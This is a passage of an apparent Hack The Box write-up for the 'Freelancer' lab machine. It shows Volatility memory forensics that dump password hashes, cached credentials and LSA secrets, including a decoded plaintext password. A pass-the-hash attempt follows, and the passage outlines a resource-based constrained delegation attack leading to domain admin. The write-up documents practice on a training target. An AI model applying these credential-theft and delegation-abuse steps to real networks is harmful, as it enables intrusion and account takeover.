now we can extract the archive with `7z x MEMORY.7z`

```zsh
❯ vol -f MEMORY.DMP windows.info
Volatility 3 Framework 2.28.0
Progress:  100.00		PDB scanning finished
Variable	Value

Kernel Base	0xf8060f019000
DTB	0x1aa000
Symbols	file:///home/nicetrykiddo/.cache/volatility3/symbols/windows/ntkrnlmp.pdb/EF9A48AFA50FF07C616585BB01919536-1.json.xz
Is64Bit	True
IsPAE	False
layer_name	0 WindowsIntel32e
memory_layer	1 WindowsCrashDump64Layer
base_layer	2 FileLayer
KdDebuggerDataBlock	0xf8060f416a80
NTBuildLab	17763.1.amd64fre.rs5_release.180
CSDVersion	0
KdVersionBlock	0xf8060f419f10
Major/Minor	15.17763
MachineType	34404
KeNumberProcessors	2
SystemTime	2023-10-04 17:33:02+00:00
NtSystemRoot	C:\Windows
NtProductType	NtProductServer
NtMajorVersion	10
NtMinorVersion	0
PE MajorOperatingSystemVersion	10
PE MinorOperatingSystemVersion	0
PE Machine	34404
PE TimeDateStamp	Sun Nov 10 07:20:39 2075
```

```zsh
❯ vol -f MEMORY.DMP windows.registry.hashdump
Volatility 3 Framework 2.28.0
Progress:  100.00		PDB scanning finished
User	rid	lmhash	nthash

Administrator	500	aad3b435b51404eeaad3b435b51404ee	725180474a181356e53f4fe3dffac527
Guest	501	aad3b435b51404eeaad3b435b51404ee	31d6cfe0d16ae931b73c59d7e0c089c0
DefaultAccount	503	aad3b435b51404eeaad3b435b51404ee	31d6cfe0d16ae931b73c59d7e0c089c0
WDAGUtilityAccount	504	aad3b435b51404eeaad3b435b51404ee	04fc56dd3ee3165e966ed04ea791d7a7
```

but the hashes doesn't work

```zsh
❯ nxc winrm 10.129.2.225 -d freelancer.htb -u administrator -H 725180474a181356e53f4fe3dffac527
WINRM       10.129.2.225    5985   DC               [*] Windows 10 / Server 2019 Build 17763 (name:DC) (domain:freelancer.htb)
WINRM       10.129.2.225    5985   DC               [-] freelancer.htb\administrator:725180474a181356e53f4fe3dffac527
```

we can also dump caches and lsa secrets

```powershell
❯ vol -f MEMORY.DMP windows.registry.cachedump
Volatility 3 Framework 2.28.0
Progress:  100.00		PDB scanning finished
Username	Domain	Domain name	Hash

Administrator	FREELANCER	FREELANCER.HTB	67 a0 c0 f1 93 ab d9 32 b5 5f b8 91 66 92 c3 61
lorra199	FREELANCER	FREELANCER.HTB	7c e8 08 b7 8e 75 a5 74 71 35 cf 53 dc 6a c3 b1
liza.kazanof	FREELANCER	FREELANCER.HTB	ec d6 e5 32 22 4c ca d2 ab cf 23 69 cc b8 b6 79
❯ vol -f MEMORY.DMP windows.registry.lsadump
Volatility 3 Framework 2.28.0
Progress:  100.00		PDB scanning finished
Key	Secret	Hex

$MACHINE.ACC	
f0 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ................
a6 80 a4 af 30 e0 45 06 64 19 c6 f5 2c 07 3d 73 ....0.E.d...,.=s
82 41 fa 9d 1c ff 59 1b 95 15 35 cf f5 32 0b 10 .A....Y...5..2..
9e 65 22 0c 1c 9e 4f a8 91 c9 d1 ee 22 e9 90 c4 .e"...O....."...
76 6b 3e b6 3f b3 e2 da 67 eb d1 98 30 d4 5c 0b vk>.?...g...0.\.
a4 e6 e6 df 93 18 0c 0a 74 49 75 06 55 ed d7 8e ........tIu.U...
b8 48 f7 57 68 9a 68 89 f3 f8 f7 f6 cf 53 e1 19 .H.Wh.h......S..
6a 52 8a 7c d1 05 a2 ec ce fb 2a 17 ae 5a eb f8 jR.|......*..Z..
49 02 e3 26 6b bc 5d b6 e3 71 62 7b b0 82 8c 2a I..&k.]..qb{...*
36 4c b0 11 19 cf 3d 2c 70 d9 20 32 8c 81 4c ad 6L....=,p. 2..L.
07 f2 b5 16 14 3d 86 d0 e8 8e f1 50 40 67 81 5e .....=.....P@g.^
d7 0e 9c cb 86 1f 57 39 4d 94 ba 9f 77 19 8e 9d ......W9M...w...
76 ec ad f8 cd b1 af da 48 b8 1f 81 d8 4a c6 25 v.......H....J.%
30 38 9c b6 4d 41 2b 78 4f 0f 73 35 51 a6 2e c0 08..MA+xO.s5Q...
86 2a c2 fb 26 1b 43 d7 99 90 d4 e2 bf bf 4d 7d .*..&.C.......M}
4e eb 90 cc d7 dc 9b 48 20 28 c2 14 3c 5a 60 10 N......H (..<Z`.
71 2e 6c fb a1 c9 49 97 42 62 ae 9a 28 1c 2a d2 q.l...I.Bb..(.*.	f0 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 a6 80 a4 af 30 e0 45 06 64 19 c6 f5 2c 07 3d 73 82 41 fa 9d 1c ff 59 1b 95 15 35 cf f5 32 0b 10 9e 65 22 0c 1c 9e 4f a8 91 c9 d1 ee 22 e9 90 c4 76 6b 3e b6 3f b3 e2 da 67 eb d1 98 30 d4 5c 0b a4 e6 e6 df 93 18 0c 0a 74 49 75 06 55 ed d7 8e b8 48 f7 57 68 9a 68 89 f3 f8 f7 f6 cf 53 e1 19 6a 52 8a 7c d1 05 a2 ec ce fb 2a 17 ae 5a eb f8 49 02 e3 26 6b bc 5d b6 e3 71 62 7b b0 82 8c 2a 36 4c b0 11 19 cf 3d 2c 70 d9 20 32 8c 81 4c ad 07 f2 b5 16 14 3d 86 d0 e8 8e f1 50 40 67 81 5e d7 0e 9c cb 86 1f 57 39 4d 94 ba 9f 77 19 8e 9d 76 ec ad f8 cd b1 af da 48 b8 1f 81 d8 4a c6 25 30 38 9c b6 4d 41 2b 78 4f 0f 73 35 51 a6 2e c0 86 2a c2 fb 26 1b 43 d7 99 90 d4 e2 bf bf 4d 7d 4e eb 90 cc d7 dc 9b 48 20 28 c2 14 3c 5a 60 10 71 2e 6c fb a1 c9 49 97 42 62 ae 9a 28 1c 2a d2
DefaultPassword
00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ................
06 40 66 f5 b2 07 0f 1f 39 98 cf 80 f3 2d a1 5a .@f.....9....-.Z	00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 06 40 66 f5 b2 07 0f 1f 39 98 cf 80 f3 2d a1 5a
DPAPI_SYSTEM	
2c 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ,...............
01 00 00 00 cf 1b c4 07 d2 72 ad e7 e7 81 f1 7f .........r......
6f 3a 3f c2 b8 2d 16 bc 6d 21 0a b9 88 89 fa c8 o:?..-..m!......
82 9a 15 26 a5 d6 a2 f7 6f 8f 9d 53 00 00 00 00 ...&....o..S....	2c 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 01 00 00 00 cf 1b c4 07 d2 72 ad e7 e7 81 f1 7f 6f 3a 3f c2 b8 2d 16 bc 6d 21 0a b9 88 89 fa c8 82 9a 15 26 a5 d6 a2 f7 6f 8f 9d 53 00 00 00 00
NL$KM	
40 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 @...............
63 4d 9d 4c 85 ef 33 ff a5 e1 4d e2 dc a1 20 75 cM.L..3...M... u
d2 20 ea a9 bc e0 db 7d be 77 e9 be 6e ad 47 ec . .....}.w..n.G.
26 02 e1 f6 bf f5 c5 cc f9 d6 7a 16 49 1c 43 c5 &.........z.I.C.
77 6d e0 a8 c6 24 15 36 bf 27 49 96 19 b9 63 20 wm...$.6.'I...c
fe 89 05 90 9f 59 81 75 c9 30 e9 b1 70 81 8d 39 .....Y.u.0..p..9	40 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 63 4d 9d 4c 85 ef 33 ff a5 e1 4d e2 dc a1 20 75 d2 20 ea a9 bc e0 db 7d be 77 e9 be 6e ad 47 ec 26 02 e1 f6 bf f5 c5 cc f9 d6 7a 16 49 1c 43 c5 77 6d e0 a8 c6 24 15 36 bf 27 49 96 19 b9 63 20 fe 89 05 90 9f 59 81 75 c9 30 e9 b1 70 81 8d 39
_SC_MSSQL$DATA	
2a 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 *...............
50 00 57 00 4e 00 33 00 44 00 23 00 6c 00 30 00 P.W.N.3.D.#.l.0.
72 00 72 00 40 00 41 00 72 00 6d 00 65 00 73 00 r.r.@.A.r.m.e.s.
73 00 61 00 31 00 39 00 39 00 00 00 00 00 00 00 s.a.1.9.9.......	2a 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 50 00 57 00 4e 00 33 00 44 00 23 00 6c 00 30 00 72 00 72 00 40 00 41 00 72 00 6d 00 65 00 73 00 73 00 61 00 31 00 39 00 39 00 00 00 00 00 00 00
_SC_SQLTELEMETRY$DATA	
00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ................
5b 7b 76 86 4d 05 41 93 3d 55 4b d2 23 cd 71 09 [{v.M.A.=UK.#.q.	00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 5b 7b 76 86 4d 05 41 93 3d 55 4b d2 23 cd 71 09
```

we have plaintext readable password `PWN3D#l0rr@Armessa199`



these creds work on lorra199
running bloodhound gives us the path `lorra199` has  `GenericWrite` over DC

now we can abuse RBCD using addcomputer.py then rbcd.py then getST.py and then finally dumping creds giving admin hashes which is same path as `Support` HTB machine 